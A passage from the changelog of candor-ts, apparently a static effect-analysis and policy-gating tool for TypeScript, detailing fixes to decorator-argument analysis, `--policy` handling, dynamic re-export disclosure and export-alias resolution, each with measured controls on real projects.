  **UNATTRIBUTABLE, DISCLOSE RATHER THAN DROP**: when the excluded declaration's own effects hit something
  the policy denies regardless of scope, but the checker could not resolve its `implements`/`: X` target AT
  ALL inside this isolated re-parse (a `paths`/`baseUrl`-mapped import the synthetic tsconfig has no
  `paths` for is the realistic case, and sits beside the OPEN, unconfirmed conditional-exports resolution
  divergence this same rung went looking for), the finding is disclosed under a `dispatch-widened` class
  rather than silently trusted as out of scope — REUSING candor-swift's name for exactly this posture
  (`7378f4f`: "a wrong-but-visible attribution is recoverable, a silent drop is not") rather than inventing
  a second one. No SPEC clause covers either engine's use of it yet; PART_054 or a new numbered PART is the
  natural home once the two engines' shapes are designed together, per the BACKLOG entry's own instruction.
  **The resolver requires a BARE IDENTIFIER, not a qualified/namespaced reference** (`Doer`, never
  `SomeNamespace.Type`) — MEASURED on a real package (typestack/class-validator): a totally unrelated test
  file's `ValidatorJS.IsDecimalOptions` options object (an ambient THIRD-PARTY namespace type from
  `@types/validator`, unresolvable in this isolated re-parse for the mundane reason that `@types`
  auto-discovery needs a real `node_modules`) triggered the unattributable branch and disclosed under a
  policy scoped to an entirely unconnected in-scope function — an over-charge, not a fix, closed by
  requiring the reference be a plain imported identifier (the shape a project's OWN local interface is
  always reached through; a qualified namespace access is the signature of an ambient global no
  project-relative scope was ever written to reach).
  **Controls, falsified against the pre-fix binary**: both defect variants (nominal `implements`,
  pure-structural) now exit 2 naming the excluded declaration; the ORIGINAL unscoped control still exits 2
  with exactly ONE finding, no duplicate from the widened scope test; the finding names the excluded
  declaration, never the in-scope caller; an excluded conformer reached only through a DIRECT, concrete-type
  call (no shared-interface dispatch site at all) stays UNMATCHED — isolating the fix's caller-set from the
  coincidental-shared-target false positive a naive flat-callgraph reconstruction would have produced; the
  `dispatch-widened` fallback fires on a genuinely unresolvable `implements` target and stays silent on a
  qualified/namespaced one. **Real-world over-charge check**: candor-ts's own repo, `js-yaml`, and a real
  clone of typestack/class-validator (15 real `.spec.ts` files, one of which is a real, in-the-wild instance
  of exactly this bug's shape — a test-file `ValidatorConstraintInterface` conformer dispatched into from
  in-scope `registerDecorator`) all produce BYTE-IDENTICAL reports and stderr before and after this fix
  under both broad and `registerDecorator`-scoped policies.
  Surface inventory: the CLI (`--json`/`--gate-json`/`--policy`) is the sole PRODUCER of `outOfScope`, fixed
  here directly. MCP (`mcp.mjs`) and LSP (`lsp.mjs`) both read `outOfScope` from an already-written report
  via `Q.loadReport` — never recompute it — so they inherit the fix from a fresh scan with no code change of
  their own; `watch.mjs` spawns this same `scan.mjs` binary as a child process, same inheritance.
  `query.mjs`'s `gate --report`/`fix`/`fix-gate`/`whatif`/`unverified` all treat `outOfScope` as an opaque
  producer-supplied dominance signal (§3.1 route equality) and never re-derive scope over it, so none of
  them independently carries this class of bug. Seven new process-level tests in `test.mjs`.

- **`--policy` is now a usage error (exit 2) on eleven descriptive/comparative verbs that never honoured
  it: `show`/`where`/`callers`/`map`/`diff`/`containment`/`reachable`/`path`/`impact`/`blindspots`/`tour`.**
  BACKLOG "`--policy` accept-and-drop is THREE engines, not one" (candor-java `37c9b10` is the reference
  fix; this is the ts port). `parseCanonical` accepted `--policy <file>` for every verb — the §3.3.1
  grammar line requires that — but only STORED it into `policyFile` for a verb invoked with
  `{policy: true}`; these eleven parsed it and then never read the variable again. Verified at HEAD
  2026-08-28 against a real scan: every one of them produced BYTE-IDENTICAL output with and without
  `--policy`, no diagnostic either way — the user passes a policy, gets an answer computed WITHOUT it,
  and nothing discloses the difference (the [[candor-scan-guards]] config-disclosure class inverted: there
  a key was reported ignored WHILE honoured; here a flag is accepted WHILE dropped). None of SPEC §3.1's
  pinned JSON shapes for these eleven carries a policy-derived field (checked each one, not assumed —
  including `blindspots`/`containment`, which read as though they might and do not), so there is nothing
  for `--policy` to do here; this is the same shape `gains` already carried and already refused with its
  own tailored message. One shared check (`DESCRIPTIVE_NO_POLICY` in `query.mjs`, fired before the switch
  on `cmd`, before any report resolution/loading) applies `gains`' ⟨0.18⟩ rule ("a not-applicable flag is
  an exit-2 error, never a silent swallow") to its ten siblings, naming `gate`/`whatif`/`fix`/`fix-gate`/
  `unverified` as the policy-relative alternatives. candor-ts has no `rewire` verb, so java's twelfth
  member of that set does not exist here. **Controls, falsified against the pre-fix binary**: every verb
  that already threads `--policy` (`gate`/`whatif`/`fix`/`fix-gate`/`unverified`/`gains`) is byte-identical
  pre- and post-fix, WITH `--policy` present; every one of the eleven newly-rejecting verbs is
  byte-identical to the pre-fix binary when `--policy` is ABSENT. `CANDOR_POLICY` (env) and a checked-in
  `.candor/config` `policy` key stay INERT on all eleven, same as they already were on `gains` — an
  existing spec-sanctioned gap, not a new inconsistency this fix introduces.
  **Same surface, MCP**: `candor_show`/`candor_where`/`candor_callers`/`candor_map`/`candor_diff`/
  `candor_containment`/`candor_reachable`/`candor_path`/`candor_impact`/`candor_blindspots` never declared
  a `policy` property in their tool schemas and never read `args.policy` — a caller who reasons "the
  sibling tools (`candor_whatif`/`candor_fix`/`candor_gate`/`candor_unverified`) take `policy`, this one
  probably does too" hits the identical hazard the CLI had. Measured the same way: `candor_where`/
  `candor_show` returned byte-identical results with and without a `policy` argument. Also found on this
  sweep and fixed alongside it: **`candor_gains` had the same gap on this surface** — unlike the CLI's
  `gains`, which has always refused `--policy`, the MCP tool never did. The `tools/call` dispatcher now
  refuses any `policy` argument for a tool whose OWN schema does not declare `policy` as a property —
  derived from each tool's schema rather than a maintained name list, so a future tool that legitimately
  wants `policy` needs no entry here; it lists `policy` among its own properties and reads it, and the
  check gets out of its way. **LSP has no equivalent gap**: its only two `workspace/executeCommand`
  commands (`candor.whatif`, `candor.fix`) take no per-call `policy` argument at all — both resolve the
  live discovered policy (`CANDOR_POLICY` / `.candor/config`) server-side, the same source the standing
  diagnostics use, so there is no descriptive-verb command surface on this route to have the bug in the
  first place. One pre-existing test (`test.mjs`, the ⟨0.28⟩ "given no value" battery) asserted that
  `where Fs --report R --policy --json` diagnoses "--policy was given no value" — true before this fix,
  since `where` still threaded `--policy` into shape-checking; superseded now that `where` rejects
  `--policy` outright before any value is inspected (the same precedence `gains` already used), so the row
  was updated to assert the new, more specific ⟨0.34⟩ diagnostic. The "given no value" mechanism itself
  stays covered by the neighbouring `gate` row, unaffected by this rung.

- **⟨0.34⟩ ITEM 1: the ⟨0.33⟩ cross-policy remedy now names its ACTUAL cause — message-only, verdict and
  `--gate-json`/`whatif --json` unchanged.** `gate --report` and the LSP's live diagnostics (which also
  drive `candor.whatif`) name a report whose peek was bounded by a deny set narrower than the policy in
  force as *"this report's peek was bounded by the deny set its producing scan held, and that set does not
  cover N rule(s) of this policy"* — TRUE of a ≥⟨0.33⟩ producer that genuinely scanned under a different
  deny set, but MISLEADING of a report that predates ⟨0.33⟩ entirely: such a producer never had a
  `scannedUnder` key to hold ANY deny set in, so "does not cover" reads as "chose a different policy" where
  the truth is "could not yet record one". Both readers now check the report's own envelope `spec` (new
  `query-core.mjs` `specPredates`, unparseable/absent treated as predating) and print a second sentence
  naming the real cause and the remedy ("re-scan with a 0.33+ engine under THE SAME policy") whenever every
  report that contributed to the cause predates the rung; a SINGLE ≥⟨0.33⟩ contributor keeps the original
  sentence, because for that report the narrower deny set is real. The version is used ONLY to choose which
  of two already-true sentences to print — SPEC ⟨0.34⟩ explicitly RULED OUT a version floor for the
  VERDICT (a report's age cannot license certification: a pre-⟨0.33⟩ producer's peek was still bounded by
  SOME policy nobody here can see, so refusing is correct either way).
  Route inventory (mandatory per the corpus brief, swept rather than scoped to the verb touched first):
  `reportUnaskedRulesDetail` (feeding `reportCompleteness`, hence `whatif`/`fix-gate`/`unverified` and the
  MCP tools sharing it) and `loadGateReport`'s own copy (feeding `gate --report` and `candor_gate`) are the
  ONLY two places in this engine that ever compute the cause — confirmed by grep, not assumed — and each
  now carries the identical spec-driven choice from the identical per-report accounting. Of the two places
  that turn the cause into PROSE, only `query.mjs`'s `gate --report` stderr and `lsp.mjs`'s
  `discloseIncompleteness` (shared by the standing diagnostics and `candor.whatif`) ever did; the CLI
  advisory verbs (`whatif`/`fix-gate`/`unverified`) and every MCP tool disclose this cause as a bare
  `unaskedRules` array with no accompanying sentence, so there was no prose to reword there. `candor-scan`'s
  own `--policy` route structurally cannot raise this cause at all (`scannedUnder` always covers its own
  run's policy by construction, confirmed: it never even references `unaskedRules`), so §3.1 byte-equality
  between `scan --policy`'s `--gate-json` and `gate --report`'s was never at risk. Two test fixtures (one
  in `test-mcp.mjs`, duplicated across its two ⟨0.30⟩/⟨0.32⟩/⟨0.33⟩ blocks; one in `test.mjs`'s ⟨0.33⟩
  no-`scannedUnder` row) paired a spec with a `scannedUnder` shape no real engine at that spec could have
  produced (a `spec` too old to have written the key it writes, and the mirror — a `spec` new enough to
  have written the key beside a report that omits it while claiming to model "the shape every pre-⟨0.33⟩
  report is in") — corrected rather than left to pass by coincidence. Controls (falsified against the
  pre-change binary first): a ≥⟨0.33⟩ report's message is byte-identical to the pre-⟨0.34⟩ text; a
  pre-⟨0.33⟩ report's message names the real cause on both the CLI and the LSP log channel and never says
  "does not cover" (the pre-change binary, confirmed via a hand-built fixture, printed the misleading
  sentence for it); the `--gate-json` document carries no new key and is identical between the two causes;
  `reportCompleteness` and `loadGateReport` agree on the cause-naming flag over identical bytes (new
  `test-unit.mjs` row, offline).

- **fix: two of R57's own residual shapes closed — a raw effect or closure embedded directly in a
  decorator's ARGUMENT DATA no longer vanishes; a third stays open, measured rather than guessed.**
  candor-spec SOUNDNESS.md R64, filed live-reproducing R57's own pinning row the day after `0a5d493`
  shipped. R57 minted a unit for an ANONYMOUS decorator VALUE (direct, or a factory's callee) but never
  reached into a factory's ARGUMENTS — so `@Decorate(fs.readFileSync(...))` (a raw effect evaluated
  directly as the argument) and `@Factory({ init: () => { fs.readFileSync(...) } })` (a closure nested in
  the argument DATA, not the call chain — the real TypeORM `@Column({ default: () => … })` idiom) climbed
  straight through the object literal/argument list to `enclosing()`'s Decorator guard with nothing behind
  them: silent, `functions: []`, `deny Fs` exit 0. A third shape — an EXTERNAL body-less decorator
  reference (`@ExternalDecorator()` from an unread dependency) — is the same silent gap but is NOT fixed
  here; see the measurement below.
  THE FIX: `enclosing()` now tracks the child it climbed FROM at each step (`prev`). When the current node
  is the decorator's OWN call/new-expression and `prev` is one of ITS ARGUMENTS (not the callee), it mints
  a `<decorator-arg>@<pos>` unit (keyed to the decorator's own call, `unitKind: "initializer"`, mirroring
  `staticBlockUnit`/`moduleUnit`) instead of falling through to the Decorator guard — every effect/call
  anywhere in ONE decorator's argument list shares that one unit. The decorator's OWN top-level application
  (`prev` still unset — R57's original case, and R64 shape 3) is untouched: the Decorator guard still
  returns `null` for it, exactly as before.
  WHY SHAPE 3 STAYS OPEN, MEASURED NOT GUESSED: R57's commit rejected a blanket fix on the argument that it
  would mint an entry for nearly every decorated declaration in real framework code, but had never actually
  measured that against decorator-bearing code (its own corpus had none). This fix's shapes 1/2 change
  targets ONLY argument DATA, so it was measured directly; an experimental blanket variant that ALSO mints
  for the decorator's own application (simulating the rejected fix) was measured separately, against THREE
  real corpora with dependencies genuinely installed: byte-identical to the narrow fix on a real NestJS +
  TypeORM application (`lujakob/nestjs-realworld-example-app`) and on TypeORM's own 513-file functional
  test suite (`typeorm/typeorm`, `test/functional/{columns,relations,entity-schema,repository,
  query-builder}`, re-pointed at the real installed package so its decorators actually resolve) — but +42
  new report rows (52% over the base 80) on a real Angular application (`gothinkster/
  angular-realworld-example-app`, deps installed): every bare `@Injectable()`/`@Component()`/`@Pipe()`
  application gained its own `invisible`-only row. Zero fabricated effects in any of the three — the cost
  is report-row inflation, not wrong verdicts — but on the corpus most likely to be gated in CI, it
  reproduces exactly the flood R57 measured-by-argument and this fix measured directly. Left open.
  OVER-CHARGE CONTROL, the narrow (shipped) fix, measured on the SAME three real corpora: zero existing
  functions' `inferred` changed, zero new `Unknown` entries, on all three. The only real-world hits were on
  the TypeORM corpus — 3 new `<decorator-arg>` units, all `inferred: []`, disclosing `invisible: ["dedent"]`
  (a genuine, unmodified `@VirtualColumn({ query: (alias) => sql\`...\` })` closure calling into an unread
  `dedent` import) — an honest disclosure of a real blind spot, never a fabricated effect. `analyzed.count`
  moved (+105 on the NestJS+TypeORM app, +548 on the TypeORM corpus, +28 on the Angular app — new units
  minted and found pure) while `functions.length` (the report surface) did not, on two of the three; the
  Angular number above is the one exception, and it is the blanket variant's number, not this fix's.
  Falsified against the pre-fix binary (`9a8a5c7`, before this commit): the three fixtures below all read
  `functions: []`/`deny Fs` exit 0 pre-fix; shapes 1 and 2 read the disclosed effect/exit 1 post-fix, shape
  3 is unchanged on both. `node test.mjs --parallel`: 1613 passed, 0 failed (was 1605).

- **R64 shapes 1/2 over-charge measurement widened from 3 corpora to 7 — BACKLOG "A3" reproduced, judgment
  ACCEPT AS-IS, no code change.** The prior entry's over-charge control ran on three corpora that barely
  exercise NestJS DI/factory idioms; an adversarial re-review (BACKLOG A3) ran the shipped (narrow) fix
  against `brocoders/nestjs-boilerplate` (13k stars, deps genuinely `npm install`ed off its checked-in
  lockfile) and found **22 new `<decorator-arg>` rows on a base of 233 (+9.4%)**. Reproduced exactly here,
  independently: 22 new rows, 21 carrying `invisible:[…]` (class-transformer's `@Transform`, NestJS's
  `ConfigModule.forRootAsync`/`PassportStrategy`-style factory wiring), 4 honest `Unknown` disclosures, and
  **one genuine, previously-silent `Db` effect** — `TypeOrmModule.forRootAsync({ dataSourceFactory: async
  (o) => new DataSource(o).initialize() })` inside `@Module(...)`'s argument tree, exactly the shape this
  fix exists to catch (`deny Db` now names it; pre-fix it was invisible even though the policy already
  failed on other grounds). Zero fabrications; all 233 pre-existing rows byte-identical.
  WIDENED to three more real corpora, none of them cherry-picked for a clean result:
  `mikro-orm/nestjs-realworld-example-app` (+7 of 73 — 2 genuine previously-silent `Clock` effects from
  MikroORM's own canonical `@Property({ onCreate: () => new Date() })` lifecycle-hook idiom),
  `NarHakobyan/awesome-nest-boilerplate` (+2 of 127), `w3tecch/express-typescript-boilerplate`
  (routing-controllers + TypeORM, +0 of 100). Also re-verified the ORIGINAL three independently rather than
  trusting the prior commit's own numbers: `lujakob/nestjs-realworld-example-app` +0/67 and
  `gothinkster/angular-realworld-example-app` +0/80 both match; `typeorm/typeorm`'s `test/functional` suite
  +3/7 matches in count, though under a pnpm-managed `node_modules` the disclosed package name reads
  `.pnpm` rather than `dedent` — a real, separate cosmetic defect in the invisible-package-name path
  extraction (assumes an npm-flat layout), filed as a residual and NOT fixed here; it is orthogonal to R64
  and affects `invisible[]`'s label quality generally, not this fix's minting decision.
  ROW GROWTH IS CORPUS-DEPENDENT (0%–9.6% across the seven) AND TRACKS GENUINE DI/FACTORY DENSITY, NOT A
  FLOOD: across all seven corpora (~615 analyzed functions total), a decorator-arg unit minted with
  NEITHER an `invisible` entry NOR an `inferred` effect occurred **zero times** — confirmed further with a
  targeted control fixture, `@Column({ default: () => 42 })` (a closure with no calls at all), which mints
  nothing. The narrowing floated when R64 was filed ("only mint when the argument reaches an effect or an
  unread import") is therefore already this implementation's behaviour, not an available improvement — the
  existing pure-function emission gate already applies to `<decorator-arg>` units. The rejected blanket
  variant's own +52%/Angular number (measured in the entry above) is a **different fix** (it also mints on
  shape 3, the decorator's own bare application) on a different axis and is not a same-mechanism comparison
  to this fix's 0–9.6%. No code changed by this measurement; shape 3 stays open, unaffected.

## [0.33.1] — 2026-08-27

- **⚠ the fifth "neither voice fired" instance — a DYNAMIC re-export loop — is disclosed, not resolved,
  closing the family `1d4f648` filed rather than fixed.** `Object.keys(impl).forEach(k => { exports[k] =
  impl[k]; })` binds an export name to a RUNTIME STRING: unlike the four export-alias shapes fixed before
  it, there is no per-statement match to make — the bound name does not exist until the loop runs, so
  minting an alias for it would be a guess, not analysis. CONFIRMED that reading by reproducing the exact
  three-conjunct silence chained (`--dep-inits`): `node_modules/rkit/index.js` copies `{ thing, other }`
  from an `impl` object onto `exports` via the loop above (`thing` does `fs.writeFileSync`, `other` is
  pure), `index.d.ts` declares both ambiently; `deny Fs Unknown` on a consumer calling `thing()` read
  `policy ✓` at exit 0 before this fix — the named join misses (no static assignment ever names `thing`),
  the covered-package arm correctly declines (SPEC §2 rule 3: a covered report's silence under a key is
  that key's purity claim), and `unanswerableKey` correctly says a plain ambient function decl is
  answerable in general. FIXED by disclosure at the one place that trusts a covered package's silence
  (`disclosureTail`): the producer's own walk now recognizes THREE spellings of "this module performs a
  dynamic re-export" — `exports[k] = …`/`module.exports[k] = …` (a non-literal element-access key),
  its `Object.defineProperty(exports, k, …)` descriptor twin (the shape TypeScript's own `__createBinding`
  helper and date-fns's published `fp.cjs` both use), and the whole-object reassignment's computed-property
  spelling (`module.exports = { [k]: … }`) — and counts them (`envelope.dynamicReexport.count`, omitted
  when zero, the same wire-compatibility rule as every other envelope field on this file). NEVER
  resolves a single name. A chained consumer (`--dep-inits`/`CANDOR_DEPS`/`--workspace` — one loader, so
  all three inherit the fix at once) reads the count and, only where the existing `unanswerableKey`
  disclosure is silent AND the package is otherwise covered, discloses `Unknown` with
  `reflect:dynamic-reexport:<pkg>` — the same `reflect:`/dynamic-key vocabulary `reflect:defineProperty:
  dynamic-key` already uses for the single-scan runtime-accessor case, reused rather than a new class
  minted. MEASURED red→green across scan, `gate`, and the live LSP (hover + diagnostics), all reading the
  same report: before the fix, `deny Fs Unknown` was `policy ✓` at exit 0 and the LSP hover was empty over
  the real `fs.writeFileSync`; after, the gate fires `[AS-EFF-006]` at exit 1 and the hover/diagnostic both
  name `reflect:dynamic-reexport:rkit`. OVER-CHARGE CONTROL: the genuinely pure `other` gains the same
  `Unknown`, never a fabricated `Fs` — disclosure, not a guess at which effect. Quantified across 117
  installed `node_modules` packages (`corpus1-ts`, including scoped sub-packages) and 14 published npm
  tarballs (`corpus2-ts`): every package's `functions[]` is BYTE-IDENTICAL to pre-fix output (0 diffs);
  exactly three packages carry a real dynamic re-export — `@kwsites/file-exists` and `follow-redirects`
  (the bracket-write form, found in the wild, not synthetic) and date-fns@4.4.0 (736 descriptor-form call
  sites across its three published CJS barrels — `fp.cjs`, `index.cjs`, `locale.cjs` — each a whole
  namespace built this way). A FALSE-POSITIVE SOURCE was found and closed before it reached this count:
  `Object.defineProperty(exports, Symbol.toStringTag, { value: "Module" })` — esbuild/Rollup/tsup's own
  standard ESM-interop stamp, present in a large fraction of bundled CJS output
  (`@simple-git/args-pathspec`, `@simple-git/argv-parser` both tripped it)
  — carries no forwarding semantics at all (a Symbol-keyed property can never be the target of
  `import { name } from 'pkg'`), so a well-known-symbol key is excluded everywhere this pass looks for a
  "dynamic" one. Also verified cheaply, per the same commit's note that it was "added" without a check:
  the bracket-notation alias site `exports['thing'] = REF` DOES resolve correctly (a real `deny Fs`
  fires chained, exit 1) — it was the string-LITERAL bracket spelling `658e3c0`'s family already covers,
  not this fix's shape. IS A SIXTH INSTANCE CONSTRUCTIBLE? Checked and answered no, for now: the identical
  loop written inside a single project (no package boundary — `require('./impl')` with no `.d.ts`) already
  reads `Unknown[callback:reexp.thing]` today, because an untyped CommonJS `require` result gives the
  checker nothing to resolve the call ONTO in the first place — the generic unresolved-call disclosure
  already covers it, independent of this fix. The gap this fix closes is specific to the package
  boundary, where a `.d.ts` gives the checker a real (if wrong) declaration to call `unanswerableKey`
  answerable on. Full battery green: lint, 126 unit tests, 1596 behavioral tests (7 new, pinned with
  their controls), 174 MCP, 101 LSP, 16 watch, probe, fuzz, transitive-recall, self-gate, sensitivity
  battery (8/8), and the full four-way conformance suite against candor-spec (`conformance/run.sh`,
  `conformance: OK`, every PART still MATCH) — unaffected, since this rung has no spec clause of its own
  and no other engine shares this report format; the run is a pure regression check that nothing else moved.

- **`query.mjs`'s `gateLine()` had the same wrong-checkable-claim defect `658e3c0` fixed in the LSP,
  and one variant of it was WORSE than the LSP's.** MEASURED (fixtures: an unread exclusion class beside
  an Exec violation; an unanalyzed file beside an Fs violation): `gateLine()` unconditionally asserted
  `` `gate --report` exits 2 over these bytes `` — or, for the unread-only cause, "under any policy it can
  evaluate" — with no check for SPEC §3.1's precedence (violation (1) > refusal (2) > incomplete (2)). A
  coexisting certain violation makes the real exit 1, not 2, and `gateLine()` feeds `incompleteAnswerNote`,
  shared by ELEVEN verbs (`where`, `callers`, `show`, `map`, `reachable`, `containment`, `blindspots`,
  `gains`, `diff`, `tour`, `path`), so every one of them could print the false claim. FIXED with a cheap,
  side-effect-free `certainViolationOver` pre-check (discovers a policy the same way the gate-family verbs
  do when `--policy` is absent — CANDOR_POLICY, then `.candor/config` — since these eleven hold none of
  their own) and conditions the wording on it; the incompleteness-only control (no coexisting violation)
  is byte-identical.
  A FIRST ATTEMPT at this fix introduced the exact "opposite error" its own review warns against:
  folding a corrupt-report-FILE cause (`unreadable`) into the same certain-violation branch as
  `unanalyzed` claimed a false "1, not 2" dominance, when a CORRUPTION refusal is proven — against the
  real `gate` verb's own ruling — to dominate ABSOLUTELY, never the other way round. `unreadable` now
  gets its own always-unconditional arm, checked first, before the pre-check even runs.
  WIDENING THE INVENTORY (per the corpus brief's rule 9 — an audit's boundary must not be drawn around
  its own trigger) surfaced two further, confirmed instances of the identical defect, both fixed the same
  way: `advisoryNoManifestNote` and `advisoryJudgedNothingNote` (used by `whatif`/`fix-gate`/`unverified`)
  also asserted an unconditioned `` `gate --report` exits 0 `` for a `noManifest`/`judgedNothing` report
  FILE — true only when nothing else under a multi-report locator judged real content. MEASURED: a
  prefix with one silent/manifest-less sibling beside another carrying a certain `deny Fs` violation
  makes `gate --report` exit 1 (the real gate's OWN `judgedNothing` is a single union across siblings —
  "judged something as soon as ONE has" — so the violating sibling drags the whole locator into ordinary
  evaluation, unlike the advisory reader's PER-FILE `judgedNothing`/`noManifest` lists),
  while `unverified --strict`/`fix-gate --strict` printed "NOTHING DOWNSTREAM WILL CATCH THIS FOR YOU" and
  exited 0 themselves. `advisoryUnreadableNote` was checked and left alone — its `unreadable` cause is the
  same absolute, non-dominated refusal as `gateLine`'s, confirmed against the real gate's own ruling.
  A THIRD, DIFFERENT bug on the same function was also found and fixed while widening this inventory:
  `outOfScope` (⟨0.30⟩'s own exit-2 INCOMPLETE cause) had no arm in `gateLine()` at all and fell through
  to the "exits 0 … NOTHING DOWNSTREAM WILL CATCH THIS" tail meant for `judgedNothing`/`noManifest` — the
  worse of the two possible wordings on that cause, since an `outOfScope`-only report already exits 2
  before any violation is considered. MEASURED and moved to the dominated tier beside `unanalyzed`.
  `mcp.mjs`'s `candor_gate` (already checked before this fix and confirmed clean — it computes fresh per
  call) and every other live prose site asserting a `gate --report` exit code in `lsp.mjs`/`query-core.mjs`
  were swept for the same shape; none of the remaining ones carry it (`advisoryUnreadableNote`'s absolute
  refusal and `zeroRulePolicyWarn`'s zero-rule refusal are both non-dominated by construction — a
  zero-rule policy has no violation to dominate with). Full battery green: lint, 126 unit tests, 1589
  behavioral tests, 174 MCP, 101 LSP, 16 watch, probe, fuzz, transitive-recall, self-gate, effect-set
  oracle (26/26).
- **The own-`.d.ts`-shadow fix gains its pinned tests.** The fix landed with its evidence in a
  scratchpad; these 76 lines put the defect and its controls in `test.mjs` so a refactor cannot
  silently revert them. Suite: 1589 passed, 0 failed.
- **⚠ a named ambient `declare function` export whose DECLARED name differs from the dependency's own
  implementation identifier reached total silence — the fourth "neither voice fired" shape, and the most
  common yet.** MEASURED: `node_modules/mkit/index.js` has `function _internalImplName() { return
  fs.writeFileSync(...) }; module.exports = { thing: _internalImplName };` beside
  `index.d.ts`'s `export declare function thing(): void;`; `src/app.ts` does `import { thing } from
  "mkit"; export function run() { thing(); }` under `deny Fs`. Unchained, this correctly discloses
  `invisible: ['mkit']`. Chained (`--dep-inits` or `CANDOR_DEPS`) it read `policy ✓` at exit 0 — `gate
  --report` agreed, and the live LSP published no diagnostic either. ROOT CAUSE: three individually
  correct checks conjoin into silence. The named join looks up `mkit#thing` (the `.d.ts`'s declared
  name) in the chained dep's report; the dep's OWN scan hashed the same body under `mkit#_internalImplName`
  (`unitHash` derives the tail from the producer's LOCAL declaration name, never from any export alias),
  so the join correctly misses. `depCoveredPkgs.has('mkit')` is true, so the uncurated-blind-package arm
  correctly declines (SPEC §2 rule 3: a covered report's silence under a key is that key's purity claim).
  And `unanswerableKey` correctly returns `null` for a plain named ambient `FunctionDeclaration`, because
  its own invariant says a body could exist under that key in some implementation — which is true in
  general, just false for THIS declaration, whose only implementation lives under a DIFFERENT name.
  Considered and rejected: widening `unanswerableKey`'s enumeration (any named-join miss over a chained
  dep discloses `Unknown`) would flood every function a dep legitimately never exports under that exact
  spelling; and the §2.2-disagreement idea ("did the report analyse this NAME at all?") is not
  computable from the wire — `analyzed.digest` is one opaque whole-set FNV-1a fingerprint, not a
  per-name membership index, so a consumer cannot ask it about `thing` in isolation.
  FIX resolves at the PRODUCER instead of hedging at the consumer: teach the report-writer to recognize a
  CJS export-alias — `module.exports = { NAME: identifier }`, `exports.NAME = identifier`, and
  `module.exports.NAME = identifier`, where the right-hand side is a bare Identifier reference to a
  declaration this same scan already minted a unit for (resolved through `checker.getSymbolAtLocation`
  + `getAliasedSymbol`, the same move `5b9cfd5`'s `.d.ts`-shadow redirect uses, so it also threads
  through a `require()`-based cross-file re-export, e.g. `index.js`'s `module.exports.sync =
  requiredImpl` aggregating a sibling file's export under a public name) — and mint a SECOND report
  entry for the SAME unit under the exported name's own hash, sharing every effect-accumulating `Set`
  with the original so the pass-3 fixpoint computes one answer for both keys. `unitHash` is corrected via
  a small `aliasHashTail` side-table (the alias shares its rec's `local` field with the original, so
  `unitHash` needs to know which of the two names it is being asked for). CLASSES ARE EXCLUDED ON
  PURPOSE: `export class X {}` compiles to a SELF-referential `exports.X = X`, and `X`'s own unit is the
  synthesized `X.constructor`, not bare `X` — treating the export statement as a rename candidate would
  mint a spurious SECOND contributor to a hash a `new X()` call already joins correctly (measured against
  date-fns's `ValueSetter`, caught before it shipped). CONTROLS: a dep report that genuinely lists a
  function as pure (`pkit`'s `pureThing` alias of a pure `_pureInternal`) stays silent in `functions[]`
  end-to-end — `analyzed.count` grows to include the alias, `policy ✓` unmoved; unchained scans, and
  named joins where the declared name already matches the implementation, are untouched (the alias qual
  equals the original qual and is skipped). Quantified across 14 published npm tarballs (`corpus2-ts`)
  and 113 installed `node_modules` packages (`corpus1-ts`): 13 new report entries in each corpus,
  every one an honest `Unknown` disclosure or a resolved real effect (never a fabrication), spot-checked
  including zod's `v4/mini` reserved-word exports (`exports.null`/`void`/`enum`/`catch`/`instanceof` for
  `_null`/`_void`/`_enum`/`_catch`/`_instanceof`) and get-package-type's `require()`-aggregated
  `index.js`'s `.sync` re-export of `sync.cjs`'s `getPackageTypeSync`. The three previously-fixed defects
  (`.d.ts`-shadow, `--dep-inits` call/construct-signature silence, the whole-module-name-collision
  fabrication) stay fixed, byte-identical against pre-fix output. `gate --report` and the live LSP both
  follow from the corrected report with no separate fix needed on either route.
  Separately, lower severity: the LSP's incompleteness disclosure asserted a fixed `gate --report`/CI
  exit code (2, INCOMPLETE) that is wrong whenever a certain violation ALSO fires elsewhere in the same
  report — `query.mjs`'s own documented precedence (SPEC §3.1 `7271c69`) has a firing rule dominate a
  refusal, so the real exit is 1. `discloseIncompleteness` now names whichever is true.

- **⚠ the export-alias fix above was `BinaryExpression`-only; the FOURTH shape sharing its RHS was a
  different node entirely and stayed silent.** MEASURED: `node_modules/gkit/index.js` has
  `function _internalImplName() { return fs.writeFileSync(...) }` beside `Object.defineProperty(exports,
  "thing", { enumerable: true, get: function () { return _internalImplName; } })` — TSC's OWN standard
  CommonJS emit for `export { x } from './impl'`, and what webpack/rollup's ESM<->CJS interop shims emit
  too, so this is not an exotic shape but a large fraction of what published packages actually ship.
  Chained, `deny Fs` read `policy ✓` at exit 0 over the same three-conjunct silence as the fixed shapes.
  Considered whether a single checker-driven formulation closes the FAMILY rather than the next syntax:
  `checker.getExportsOfModule` + `getAliasedSymbol` DOES unify `exports.NAME =`/`module.exports.NAME =`/
  the bracket spelling into one alias-symbol resolution (verified — it already resolves these without any
  RHS-shape matching), but MEASURED to return zero exports for a whole-object `module.exports = {...}`
  reassignment and a non-alias symbol pointing at the bare `CallExpression` for `Object.defineProperty`
  regardless of `get`/`value` — TypeScript's own CommonJS binder does not build a unified export table for
  either, so a full family-closure is not tractable through the checker alone. FIX enumerates the
  descriptor form as a fourth candidate site (`Object.defineProperty(exports, "NAME", { get(){ return
  REF } })` / `{ value: REF }`) and — since the four sites now share one open question, "does this
  reference resolve to a unit already minted?" — widens what counts as a REF everywhere: not just a bare
  Identifier but a namespace-member access too (`impl_1.x`, what TSC emits for a CROSS-FILE `export { x }
  from './impl'`; MEASURED against this repo's own `tsc` output that `checker.getSymbolAtLocation` walks
  straight through it to the real declaration, identically to a same-file identifier), and adds the
  bracket spelling `exports['NAME'] = REF` to the existing dot-notation site. All four candidate sites now
  resolve through the identical `getSymbolAtLocation` + `getAliasedSymbol` call; `unanswerableKey` is
  untouched, and classes stay excluded for the reason already on record. CONTROLS: a genuinely pure
  aliased function (`pkit`'s `pureThing`, and a `get(){ return pureFn }` descriptor variant built for this
  fix) stays silent end-to-end; the three previously-fixed shapes are re-verified byte-identical; a
  same-file bare-identifier getter, a cross-file `impl_1.x` getter, a `value:` data descriptor, and the
  bracket spelling all mint the alias correctly; a self-referential class export through the descriptor
  form mints no spurious second hash. Quantified across the same two corpora (113 `node_modules`
  packages, 14 npm tarballs): 32 new report entries, every one spot-checked — all `Unknown`, none a
  fabricated concrete effect (the corpus's descriptor-form re-exports happen to resolve through a
  co-located `.d.ts`/`.d.cts`, which the pre-existing body-less-declaration invariant already forces to
